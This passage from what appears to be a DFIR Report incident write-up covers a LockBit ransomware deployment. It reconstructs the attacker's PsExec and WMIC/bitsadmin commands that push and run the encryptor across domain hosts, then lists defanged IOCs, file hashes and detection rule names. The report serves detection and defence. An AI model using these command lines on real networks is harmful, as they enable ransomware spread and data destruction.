"%WINDIR%\temp"
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">1. Source Host Execution</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">%WINDIR%\system32\cmd.exe /c ""%PUBLIC%\Music\share$\COPY.bat"
       └── "PsExec.exe /accepteula -d \\REDACTED -u "domain.local\Administrator" -p "REDACTED" cmd /c COPY /Y "\\REDACTED\share$\ds.exe" "%PUBLIC%\Music"
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><strong style="box-sizing: inherit; font-weight: bold;">Destination Host executing the command to copy the LockBit encryptor to the local machine:</strong></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">2. Service Execution (Destination Host)</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">PSEXESVC.exe
       └── "cmd" /c COPY /Y "\\REDACTED\share$\ds.exe" "%PUBLIC%\Music"
</pre><figure class="wp-block-image" style="margin: 0px; box-sizing: inherit; display: block;"></figure><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_052.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41624" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_052.png" alt="" width="2190" height="1622" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_052.png 2190w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_052-300x222.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_052-1024x758.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_052-768x569.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_052-1536x1138.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_052-2048x1517.png 2048w" sizes="auto, (max-width: 2190px) 100vw, 2190px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor executed the LockBit encryptor using a batch file named EXE1.bat, which leveraged PSExec to run the ransomware binary, ds.exe, on the hosts, copying it into their Windows temporary folders.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">LockBit Execution from Source host via PSExec:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">%WINDIR%\system32\cmd.exe /c ""C:\share$\EXE1.bat" "
       └── C:\share$\PsExec.exe -d @C:\share$\comps1.txt -u "domain.local\Administrator" -p "REDACTED" cmd /c %WINDIR%\temp\ds.exe -pass REDACTED
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The threat actor also utilized a modified version of WMI1.bat to distribute and execute the payload via WMI commands, targeting hosts listed in an input file. This phase exhibited similar process behavior as earlier, with wmiprvse.exe spawning the transfer tasks:</p><ol class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: decimal;"><li style="box-sizing: inherit;">LockBit Execution from Source host via WMIC:</li></ol><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">%WINDIR%\system32\cmd.exe /c ""C:\share$\WMI1.bat" "
       └── wmic /node:@C:\share$\comps1.txt /user:"domain.local\Administrator" /password:"REDACTED" process call create "cmd.exe /c bitsadmin /transfer ds \\REDACTED\share$\ds.exe %APPDATA%\ds.exe&amp;%APPDATA%\ds.exe -pass REDACTED"
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Similar to the previous WMI execution, on the remote host, wmiprvse.exe will be responsible for spawning the Bitsadmin transfer job.</p><ol class="wp-block-list" style="box-sizing: border-box; margin: 0px 0px 1.75em 1.3125em; padding: 0px 0px 0px 20px; list-style: decimal;"><li style="box-sizing: inherit;">LockBit Execution on Destination host via WMIC:</li></ol><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">wmiprvse.exe
       └── cmd.exe /c bitsadmin /transfer ds \\REDACTED\share$\ds.exe %APPDATA%\ds.exe&amp;%APPDATA%\ds.exe -pass REDACTED
           └── bitsadmin /transfer ds \\REDACTED\share$\ds.exe %APPDATA%\ds.exe
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">The entire deployment activity took approximately two hours. Despite several errors during execution, the threat actor successfully deployed the LockBit ransomware. Encrypted hosts displayed a modified desktop background, redirecting users to the ransom note.</p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_053.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41676" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_053.png" alt="" width="1233" height="594" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_053.png 1233w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_053-300x145.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_053-1024x493.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_053-768x370.png 768w" sizes="auto, (max-width: 1233px) 100vw, 1233px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_054.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41623" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_054.png" alt="" width="1434" height="1622" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_054.png 1434w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_054-265x300.png 265w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_054-905x1024.png 905w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_054-768x869.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_054-1358x1536.png 1358w" sizes="auto, (max-width: 1434px) 100vw, 1434px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 id="timeline" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#timeline" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Timeline</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41741" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2.png" alt="" width="2620" height="5534" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2.png 2620w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2-142x300.png 142w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2-485x1024.png 485w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2-768x1622.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2-727x1536.png 727w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_055-2-970x2048.png 970w" sizes="auto, (max-width: 2620px) 100vw, 2620px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"> </p><h2 id="diamond-model" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#diamond-model" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Diamond Model</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_056.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41621" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_056.png" alt="" width="3498" height="1776" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_056.png 3498w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_056-300x152.png 300w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_056-1024x520.png 1024w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_056-768x390.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_056-1536x780.png 1536w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_056-2048x1040.png 2048w" sizes="auto, (max-width: 3498px) 100vw, 3498px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><h2 id="indicators" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#indicators" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Indicators</a></h2><h3 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 24px;">Atomic</h3><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">hxxps://accessservicesonline[.]com/setup_wm.exe<br style="box-sizing: inherit;"><br style="box-sizing: inherit;">Cobalt Strike:
31.172.83[.]162:443<br style="box-sizing: inherit;">user[.]compdatasystems[.]com<br style="box-sizing: inherit;">compdatasystems[.]com<br style="box-sizing: inherit;">159.100.14[.]254:443<br style="box-sizing: inherit;">retailadvertisingservices[.]com<br style="box-sizing: inherit;"><br style="box-sizing: inherit;">SystemBC:<br style="box-sizing: inherit;">185.236.232[.]20:445<br style="box-sizing: inherit;"><br style="box-sizing: inherit;">GhostSOCKS:
91[.]142[.]74[.]28|30001
195[.]2[.]70[.]38|30001
38[.]180[.]61[.]247|30001<br style="box-sizing: inherit;">
FTP exfiltration servers:
93.115.26[.]127:21
46.21.250[.]52:21</pre><h3 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 24px;">Computed</h3><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">File: svchosts.exe
6505b488d0c7f3eaee66e3db103d7b05
bf2b396b8fb0b1de27678aab877b6f177546d1c5
b4ad5df385ee964fe9a800f2cdaa03626c8e8811ddb171f8e821876373335e63

File: dfg.exe
671b967eb2bc04a0cd892ca225eb5034
ab1777107d9996e647d43d1194922b810f198514
b79bb3302691936df7c3315ff3ba7027f722fc43d366ba354ac9c3dac2e01d03

File: svc.dll
03af38505cee81b9d6ecd8c1fd896e0e
1ac66fcc34c0b86def886e4e168030dae096927c
2389b3978887ec1094b26b35e21e9c77826d91f7fa25b2a1cb5ad836ba2d7ec4

File: Veeam-Get-Creds.ps1
0f7b6bb3a239cf7a668a8625e6332639
5263a135f09185aa44f6b73d2f8160f56779706d
18051333e658c4816ff3576a2e9d97fe2a1196ac0ea5ed9ba386c46defafdb88

File: svcmc.dll
ea327ed0a3243847f7cd87661e22e1de
450d54d5737164579416ca99af1eb3fa1d4aaff9
ced4ee8a9814c243f0c157cda900def172b95bb4bc8535e480fe432ab84b9175

File: setup_wm.exe
57f791f7477b1f7a1b3605465d054db8
bba1bc3ebf07ca3c4e2442f0ba9ea18383ce627b
d8b2d883d3b376833fa8e2093e82d0a118ba13b01a2054f8447f57d9fec67030

File: check.exe
6e91c474d90546845b1f3f9e7a33411a
9352236ad6fe8835979cf11ba5033f8f2fef0f19
3f97e112f0c5ddf0255ef461746a223208dc0846bde2a6dca9c825d9c706a4e9

File: svcmcc.dll
0aa05ebc3b6667954898cfccc4057600
c59cbd309b3393cb08a1133364ed11000fdd418d
44cf04192384e920215f0e335561076050129ad7a43b58b1319fa1f950f6a7b6

File: sd.exe
2800a10c4afae44978d906b2abaed745
84019de427aef1f1e4f32b579767bee6d0bd1e64
c1173628f18f7430d792bbbefc6878bced4539c8080d518555d08683a3f1a835

File: SETUP.bat
d9adb3dd6df169e824b2867a2b8cba89
b077ea03b207cc8b8b48b9b4f9a58dabbd39f678
7673a949181e33ff8ed77d992a2826c25b8da333f9e03213ae3a72bb4e9a705d

File: ds.exe
71c8c1a0056fd084bc32a03d9245ad10
5de1f72ffeea1ecbd287b0ca8ddb2c5264d9acb5
59c9d10f06f8cb2049df39fb4870a81999fd3f8a79717df9b309fadeb5f26ef9

File: EXE1.bat
573a213191985c555dd7e8de5f0a9cae
aa19a1648d680c3bfbee7dcc3df41ce98af8e121
ba9b879fdc304bd7f5554528fb8e858ef36ad4657fedfefb8495f43ce73fc6f1

File: EXE.bat
4457256150386acec794e9e8ee412691
c6d54322a17e754150e61f7caa91226a84b0b774
10ce939e4ee8b5285d84c7d694481ebbdf986904938d07f7576d733e830ed012

File: COPY.bat
6d44c5fb49258f285769e50830fc59af
da6771fbbcfaf195b80925cefc880794d62d61bf
3af3f2d08aa598ab4f448af1b01a5ad6c0f8e8982488ebf4e7ae7b166e027a8b

File: WMI.bat
40852fde665eb9119fcc565bd68de680
956e020206c4dc4240537d07be022e86ed918ed1
578a2ac45e40a686a5f625bbc7873becd8eb9fe58ea07b1d318b93ee0d127d4e

File: RDP.bat
996ad32c7ae2190b7fa7876df0d7b717
4a1e667e0c3550f4446903570adbe7776699d4ca
791157675ad77b0ae9feabd76f4b73754a7537b7a9a2cc74bd0924d65be680e1

File: WMI1.bat
90f9044cfee2c678fe51abd098bdfe97
e3619582f4d81ca180dee161bbe49d499b237119
c4863cc28e01713e6a857b940873b0e5caedfd1fcb9b2a8d07ffb4c0c48379d5

File: COPY1.bat
b254f8f03e61bd9469df66c189d79871
45337ae989cd62d07059f867ce62ff6b6fc90819
9bcaad9184b182965923a141f52fb75ddd1975b99ab080869896cee5879ecfad

File: DEF.bat
4794accd22271a28547fb3613ee79218
ccc6b5bf9591fa9a3d57fd48ee0c9c49a6d22da9
53828f56c6894a468a091c8858d2e29144b68d5de8ff1d69a567e97aac996026
</pre><h2 id="detections" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#detections" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">Detections</a></h2><h3 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 24px;">Network</h3><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">ET POLICY PsExec service created
ET RPC DCERPC SVCCTL - Remote Service Control Manager Access
ET POLICY SMB2 NT Create AndX Request For an Executable File
ET POLICY SMB Executable File Transfer
ET POLICY SMB2 NT Create AndX Request For a DLL File - Possible Lateral Movement
ETPRO MALWARE Cobalt Strike Related Domain in DNS Lookup
ET POLICY Possible Powershell .ps1 Script Use Over SMB
ET POLICY PE EXE or DLL Windows file download HTTP
ETPRO MALWARE Unknown Golang Backdoor Activity
ETPRO MALWARE Unknown Golang Backdoor CnC Client Request M1
ETPRO MALWARE Unknown Golang Backdoor CnC Server Response M2
ETPRO MALWARE Unknown Golang Backdoor CnC Client Request M2
ETPRO MALWARE Unknown Golang Backdoor CnC Server Response M1
ET INFO Abused File Sharing Site Domain Observed (qaz .im) in TLS SNI
</pre><h3 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 24px;">Sigma</h3><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Search rules on <a href="https://detection.fyi/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">detection.fyi</a> or <a href="https://sigmasearchengine.com/" target="_blank" rel="noreferrer noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">sigmasearchengine.com</a></p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">DFIR Public Rules Repo:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">dee0aaa1-b7d7-4be0-ac30-2add7b88d259 : Operator Bring Your Own Tools
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">DFIR Private Rules:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">1aafd4cc-cb38-498b-9365-394f71fd872c : Veeam Credential Dumping Script
b878e8c2-bfa5-4b1d-8868-a798f57d197a : Veeam Credential Dumping Script Execution
baa9adf9-a01c-4c43-ac57-347b630bf69e : Default Cobalt Strike Named Pipes
213d8255-f359-410b-ac27-e7e85c6394a8 : Suspicious Binaries in Public Folders
6df37102-c993-4133-ad3d-b12ca32e03c6 : Detect Process Creation via WMIC with Remote Node
</pre><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;">Sigma Repo:</p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">9f22ccd5-a435-453b-af96-bf99cbb594d4 : WinAPI Function Calls Via PowerShell Scripts
19d65a1c-8540-4140-8062-8eb00db0bba5 : WinAPI Library Calls Via PowerShell Scripts
1f49f2ab-26bc-48b3-96cc-dcffbc93eadf : Potential Suspicious PowerShell Keywords
df69cb1d-b891-4cd9-90c7-d617d90100ce : Suspicious FromBase64String Usage On Gzip Archive : Ps Script
1ff315dc-2a3a-4b71-8dde-873818d25d39 : New BITS Job Created Via Bitsadmin
a762e74f-4dce-477c-b023-4ed81df600f9 : Scheduled Task Created : FileCreation
93ff0ceb-e0ef-4586-8cd8-a6c277d738e3 : Scheduled Task Created : Registry
87e3c4e8-a6a8-4ad9-bb4f-46e7ff99a180 : Change PowerShell Policies to an Insecure Level
f4bbd493-b796-416e-bbf2-121235348529 : Non Interactive PowerShell Process Spawned
734f8d9b-42b8-41b2-bcf5-abaf49d5a3c8 : Remote PowerShell Session Host Process (WinRM)
8de1cbe8-d6f5-496d-8237-5f44a721c7a0 : Whoami.EXE Execution Anomaly
502b42de-4306-40b4-9596-6f590c81f073 : Local Accounts Discovery
e4a74e34-ecde-4aab-b2fb-9112dd01aed0 : Dynamic CSharp Compile Artefact
61065c72-5d7d-44ef-bf41-6a36684b545f : Elevated System Shell Spawned
0eb46774-f1ab-4a74-8238-1155855f2263 : Disable Windows Defender Functionalities Via Registry Keys
fb843269-508c-4b76-8b8d-88679db22ce7 : Suspicious Execution of Powershell with Base64
89ca78fd-b37c-4310-b3d3-81a023f83936 : Schtasks Creation Or Modification With SYSTEM Privileges
3a6586ad-127a-4d3b-a677-1e6eacdf8fde : Windows Shell/Scripting Processes Spawning Suspicious Programs
1f21ec3f-810d-4b0e-8045-322202e22b4b : Network Connection Initiated By PowerShell Process
7cccd811-7ae9-4ebe-9afd-cb5c406b824b : Potential Execution of Sysinternals Tools
0e7163d4-9e19-4fa7-9be6-000c61aad77a : CobaltStrike Named Pipe Pattern Regex
eeb2e3dc-c1f4-40dd-9bd5-149ee465ad50 : Remote Thread Creation Via PowerShell
b5de0c9a-6f19-43e0-af4e-55ad01f550af : Unsigned DLL Loaded by Windows Utility
9e9a9002-56c4-40fd-9eff-e4b09bfa5f6c : DLL Load By System Process From Suspicious Locations
61a7697c-cb79-42a8-a2ff-5f0cdfae0130 : Potential CobaltStrike Service Installations : Registry
ed74fe75-7594-4b4b-ae38-e38e3fd2eb23 : Outbound RDP Connections Over Non-Standard Tools
cdc8da7d-c303-42f8-b08c-b4ab47230263 : Rundll32 Internet Connection
1277f594-a7d1-4f28-a2d3-73af5cbeab43 : Windows Shell/Scripting Application File Write to Suspicious Folder
bcb03938-9f8b-487d-8d86-e480691e1d71 : Network Connection Initiated From Users\Public Folder
e37db05d-d1f9-49c8-b464-cee1a4b11638 : PUA : Rclone Execution
02ee49e2-e294-4d0f-9278-f5b3212fc588 : New RUN Key Pointing to Suspicious Folder
20f0ee37-5942-4e45-b7d5-c5b5db9df5cd : CurrentVersion Autorun Keys Modification
69bd9b97-2be2-41b6-9816-fb08757a4d1a : Potentially Suspicious Execution From Parent Process In Public Folder
fff9d2b7-e11c-4a69-93d3-40ef66189767 : Suspicious Copy From or To System Directory
259e5a6a-b8d2-4c38-86e2-26c5e651361d : PsExec Service File Creation
2ddef153-167b-4e89-86b6-757a9e65dcac : File Download Via Bitsadmin To A Suspicious Target Folder
d21374ff-f574-44a7-9998-4a8c8bf33d7d : WmiPrvSE Spawned A Process
d059842b-6b9d-4ed1-b5c3-5b89143c6ede : File Download Via Bitsadmin
fa34b441-961a-42fa-a100-ecc28c886725 : LSASS Access From Program In Potentially Suspicious Folder
5ef9853e-4d0e-4a70-846f-a9ca37d876da : Potential Credential Dumping Activity Via LSASS
4f86b304-3e02-40e3-aa5d-e88a167c9617 : Scheduled Task Deletion
36210e0d-5b19-485d-a087-c096088885f0 : Suspicious PowerShell Parameter Substring
5cc90652-4cbd-4241-aa3b-4b462fa5a248 : Potential Recon Activity Via Nltest.EXE
526be59f-a573-4eea-b5f7-f0973207634d : New Process Created Via Wmic.EXE
602a1f13-c640-4d73-b053-be9a2fa58b96 : HackTool : Powerup Write Hijack DLL
37ae075c-271b-459b-8d7b-55ad5f993dd8 : File or Folder Permissions Modifications
178e615d-e666-498b-9630-9ed3630381 : Elevated System Shell Spawned From Uncommon Parent Location
e6e88853-5f20-4c4a-8d26-cd469fd8d31f : Ntdsutil Abuse
</pre><h3 class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 24px;">Yara</h3><figure class="wp-block-embed" style="margin: 0px; box-sizing: inherit; display: block; overflow-wrap: break-word;"><div class="wp-block-embed__wrapper" style="box-sizing: inherit; position: relative;"><a href="https://github.com/The-DFIR-Report/Yara-Rules/blob/main/27138/27138.yar" target="_blank" rel="noopener" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);">https://github.com/The-DFIR-Report/Yara-Rules/blob/main/27138/27138.yar</a></div></figure><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">ELASTIC_Windows_Ransomware_Lockbit_369E1E94                                                                                                                                                                 
MALPEDIA_Win_Lockbit_Auto                                                                                                                                                                                   
MAL_RANSOM_LockBit_Apr23_1                                                                                                                                                                                  
MAL_RANSOM_LockBit_ForensicArtifacts_Apr23_1                                                                                                                                                                
SIGNATURE_BASE_MAL_RANSOM_Lockbit_Apr23_1                                                                                                                                                                   
SIGNATURE_BASE_MAL_RANSOM_Lockbit_Forensicartifacts_Apr23_1
CobaltStrike_Resources_Httpsstager_Bin_v2_5_through_v4_x
CobaltStrike_Resources_Xor_Bin_v2_x_to_v4_x
CobaltStrike_Sleep_Decoder_Indicator
Cobaltbaltstrike_Beacon_XORed_x86
Cobaltbaltstrike_RAW_Payload_https_stager_x86
HKTL_CobaltStrike_Beacon_4_2_Decrypt
HKTL_CobaltStrike_Beacon_Strings
HKTL_CobaltStrike_SleepMask_Jul22
HKTL_Win_CobaltStrike
SUSP_PS1_JAB_Pattern_Jun22_1
WiltedTulip_WindowsTask
Windows_Shellcode_Generic_8c487e57
Windows_Trojan_CobaltStrike_3dc22d14
Windows_Trojan_CobaltStrike_8d5963a2
Windows_Trojan_CobaltStrike_b54b94ac
Windows_Trojan_Metasploit_24338919
Windows_Trojan_Metasploit_38b8ceec
Windows_Trojan_Metasploit_7bc0f998
Windows_Trojan_Metasploit_c9773203
</pre><h2 id="mitre" class="wp-block-heading" style="box-sizing: inherit; color: rgb(34, 34, 34); font-family: Heebo, serif; font-weight: 500; line-height: 1.1; margin: 0px 0px 0.75em; font-size: 30px;"><a href="https://thedfirreport.com/2025/01/27/cobalt-strike-and-a-pair-of-socks-lead-to-lockbit-ransomware/#mitre" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(34, 34, 34);">MITRE ATT&amp;CK</a></h2><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"> </p><p style="box-sizing: inherit; margin: 0px 0px 1em; padding: 0px;"><a href="https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2.png" style="box-sizing: inherit; background-color: transparent; text-decoration: underline; color: rgb(186, 24, 24);"><img loading="lazy" decoding="async" class="aligncenter size-full wp-image-41742" src="https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2.png" alt="" width="2064" height="2338" srcset="https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2.png 2064w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2-265x300.png 265w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2-904x1024.png 904w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2-768x870.png 768w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2-1356x1536.png 1356w, https://thedfirreport.com/wp-content/uploads/2025/01/27138_057-2-1808x2048.png 1808w" sizes="auto, (max-width: 2064px) 100vw, 2064px" style="box-sizing: inherit; height: auto; max-width: 100%; border: 0px; vertical-align: middle; clear: both; display: block; margin-left: auto; margin-right: auto; contain-intrinsic-size: 3000px 1500px;"></a></p><pre class="wp-block-preformatted" style="box-sizing: border-box; overflow: auto; font-family: &quot;Courier 10 Pitch&quot;, Courier, monospace; font-size: 0.9375rem; background: rgb(238, 238, 238); line-height: 1.6; margin-bottom: 1.6em; max-width: 100%; padding: 1.6em; white-space: pre-wrap;">Credentials In Files - T1552.001
Data Encrypted for Impact - T1486
Disable or Modify Tools - T1562.001
Domain Account - T1087.002
Domain Groups - T1069.002
Domain Trust Discovery - T1482
Exfiltration Over Alternative Protocol - T1048
Exfiltration to Cloud Storage - T1567.002
Group Policy Discovery - T1615
LSASS Memory - T1003.001
Malicious File - T1204.002
Masquerading - T1036
